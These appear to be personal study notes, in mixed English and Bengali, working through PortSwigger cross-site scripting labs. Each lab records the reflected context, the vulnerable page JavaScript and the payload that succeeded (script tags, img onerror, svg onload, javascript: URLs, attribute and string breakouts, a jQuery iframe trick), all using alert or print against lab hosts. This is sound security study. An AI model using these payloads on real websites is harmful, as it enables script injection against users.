Cross-site scripting prevention can generally be achieved via two layers of defense:

# Encode data on output 
[ডাটা যখন ইউজারের সামনে দেখাবে (browser, HTML page, JSON response ইত্যাদি), তখন সেটা safe format-এ রূপান্তর করে দেখাও। <script>alert(1)</script> >>>> &lt;script&gt;alert(1)&lt;/script&gt;]

# Validate input on arrival 
[ডাটা যখন সিস্টেমে ঢুকছে (form submit, API request), তখনই চেক করো এটা acceptable কিনা। Invalid, unexpected, বা malicious data যেন সিস্টেমে ঢুকতেই না পারে।]


Lab 1: 
    Context  :
            <h1>0 search results for 'hi123'</h1> [ try to see my search reflected whare and which format]
            <h1>0 search results for '<u>hi2322'</u></h1> [see html code how react]
    Payload [ why use : html code filter korche na, CSP block,Tag strip korche ki na dekhi]
            '<script>alert(23)</script>
            "<img src=xxx onerror=alert(44)>
Lab 2: 
    Context : 
                <a id="author" href="http://">lkds</a> [try to see my search reflected whare and which format]
                <p>hi123</p> []

                <u>hoss</u> [my tag work with underline] But
                <a id="author" href="http://;&quot;&gt;&lt;script&gt;alert&lt;/script&gt;">&lt;u&gt;djjjd</a> [<>; tag filter]
        Think : 
                comment work with html tag not filter
                name and website marge with filter and email filtered in clint side. 

                try <script>alert(3)</script> in comment section. and boom
Lab 3:
    Context : 
                search box: <u>jascjxcl
                in Element :
                <h1>0 search results for '&lt;u&gt;jascjxcl'</h1>
                <img src="/resources/images/tracker.gif?searchTerms=&lt;u&gt;jascjxcl">
                Source Page:
                <script>
                        function trackSearch(query) {
                            document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
                        }
                        var query = (new URLSearchParams(window.location.search)).get('search');
                        if(query) {
                            trackSearch(query);
                        }
                    </script>
                [trackSearch(query) = function define in name query, document.write= query te jetai jeoya hobe se exicute korbe. window.location.search= URL এর query string part]
        Think :

Lab 4:
    Context :
            Comment Box : 
                        <p>&lt;u&gt;sujitpro</p> [my <> encoded in escaped]
                        name and wesite Marged and escaped [comment-escaped]
            search box : 
                        <u> tag working
                        <span id="searchMessage">sujit<u>prosad</u></span>
                        source page add some javascript : 
                        <section class=blog-header>
                        <h1><span>0 search results for '</span><span id="searchMessage"></span><span>'</span></h1>
                        <script>
                            function doSearchQuery(query) {
                                document.getElementById('searchMessage').innerHTML = query;  [aikhane jeta query deoya hobe oita innarHTML a add hobe]
                            }
                            var query = (new URLSearchParams(window.location.search)).get('search');
                            if(query) {
                                doSearchQuery(query);
                            }
                        </script>

            Think : comment box is maybe secure 
                    Search Box : jehetu ami j html tag use korbo seta innarHTML a add hobe tai try <script>alert(1)</script> ; not exicute then analysis innarHTML not support <script> tag. <script> elements inserted this way will not execute. . so i try <img src=x onerror=alert(1)> , <svg onload=alert(1)>
Lab 5:
    in comment: 
            <u>hsas  >>>>  <a id="author" href="http://lkasd.com">&lt;u&gt;hsas</a> | 02 March 2026
            <u>kask  >>>> <p>&lt;u&gt;kask</p>
            Email and website filter/encoded in serversite
                
            Think : no scope to test becouse all code r encoded in server side.  
    Feedback :
            every thin is encoded ; but have a parameter in back button . https://0af6005b03762b8e801a03e4004d00a8.web-security-academy.net/feedback?returnPath=/
            
            lets try it in <script>alert()</script>
            but it was  <a id="backLink" href="&lt;script&gt;alert(2)&lt;/script&gt;">Back</a> .  
            
            Think : jehetu amr <> encoded so let's try: javascript:alert(3) and boom. 

Lab 6:   [Not-solved]
            email filter in server
            website filter in server
            <a id="author" href="http://jdjd.com">&lt;u&gt;jsmsj</a> | 02 March 2026
            <p>&lt;u&gt;jsjsjsj</p>

        Think :  <> === is encoded, 
                now terget freamwork it uses jQuery Migrate 1.4.1. jQuery 1.8.2
                payload : https://www.linkedin.com/posts/bertrand-t-94a19117b_cybersecurity-appsec-xss-activity-7303480409735012352-FC2J 
                
                <iframe src="https://0aba007c032663458029039200490042.web-security-academy.net/#" 
                onload="this.src+='<img src=1 onerror=print(1)>'"></iframe>

Lab 7: 
        <u>priya
        <h1>0 search results for '&lt;u&gt;sujit'</h1> [Search]
        <input type="text" placeholder="Search the blog..." name="search" value="" &gt;&lt;u&gt;sujit"="">
        =======================
        <input type="text" placeholder="Search the blog..." name="search" value="&lt;u&gt;sujit">
        =======================
        "'()<>{}[]<u>sujit' >  "'()&lt;&gt;{}[]&lt;u&gt;sujit >>>>> '()&lt;&gt;{}[]&lt;u&gt;sujit"="">
        <section class="comment">
                        <p>
                        <img src="/resources/images/avatarDefault.svg" class="avatar">                            <a id="author" href="http://jdjd.com">&lt;u&gt;priya</a> | 02 March 2026
                        </p>
                        <p>&lt;u&gt;priya</p>
                        <p></p>
                    </section>
        Think  : <> is encoded
                "" is encoded
                amr input aivabe bosche. 
                <input type="text" value="USER_INPUT">
                ============
                <input type="text" value="" onfocus=alert(1)autofocus="">
Lab 8:
        <>""''{}[]():;\`\`alert, script, sujit   >>>>>  
        <section class="comment">
                        <p>
                        <img src="/resources/images/avatarDefault.svg" class="avatar">                            <a id="author" href="&lt;&gt;&quot;&quot;''{}[]():;``alert, script, sujit">&lt;&gt;""''{}[]():;\`\`alert, script, sujit</a> | 02 March 2026
                        </p>
                        <p>&lt;&gt;""''{}[]():;\`\`alert, script, sujit</p>
                        <p></p>
                    </section>

         Think : 
                <>""  encoded ; , 
                '', ``, not encoded ; 
                r jehetu amr input  href="USER_INPUT"  er vitore asche r website thik moto filter kora nai tai akta payload banate pari jeta kono kisu lage na, javascript:alert(44) seta website a inject korle e hoye jabe . 
Lab 9:
        ">hisadnaglsk  >>>>>
        <img src="/resources/images/tracker.gif?searchTerms=%22%26gt%3Bhisadnaglsk">
        <script>
                        var searchTerms = '"&gt;hisadnaglsk';
                        document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
        </script>
        <section class="blog-header">
                        <h1>0 search results for '"&gt;hisadnaglsk'</h1>
                        <hr>
                    </section>

        'alert,script,sujit '' '   >>>>>    
                        var searchTerms = 'alert,script,sujit '' ' ';
                        document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
                    <h1>0 search results for 'alert,script,sujit '' ' '</h1>
        payload: 
        ';javascript:alert(44);//'  keno kaj korlo : 
       amr input :  var searchTerms = 'USER_INPUT'; jehetu amr input <script> tag er modhe ache tahole <script> tag dile kaj korbe na, tai er vitore tahole prothome ' ; close korte hobe , tarpor payload diye pay baki tuku comment kore dile e kaj korbe .
<input type="text" placeholder="Search the blog..." name="search" value="sujit&lt;u&gt;rizvi">

<h1>0 search results for 'sujit&lt;u&gt;rizvi'</h1>

<input type="text" placeholder="Search the blog..." name="search" value="sujit"onmouseover="alert(33)">

sujit"onmouseover="alert(33)

Lab 10:
        aikhane kono search Bar, commnet, feedback kono option nai, kintu dekha jasse jokhon product er store select kora hosse tokhn product er check stock dekha jasse, kintu url a storeID er kono perameter create hosse na, jokhn inspact element kora holo tokhn akta javascript r <select> Tag er modhe stock country dekha jasse, tokhon url a jodi nije theke storeId banano jai, tobe seta county te set hosse <select tag > er modhe tar por sekhan theke select tag close kore payload dile Boom.
        <script>
                                var stores = ["London","Paris","Milan"];
                                var store = (new URLSearchParams(window.location.search)).get('storeId');
                                document.write('<select name="storeId">');
                                if(store) {
                                    document.write('<option selected>'+store+'</option>');
                                }
                                for(var i=0;i<stores.length;i++) {
                                    if(stores[i] === store) {
                                        continue;
                                    }
                                    document.write('<option>'+stores[i]+'</option>');
                                }
                                document.write('</select>');
                            </script>
        sujit</select><img src=3 onerror=alert(3)>

LAb 11:
    
                            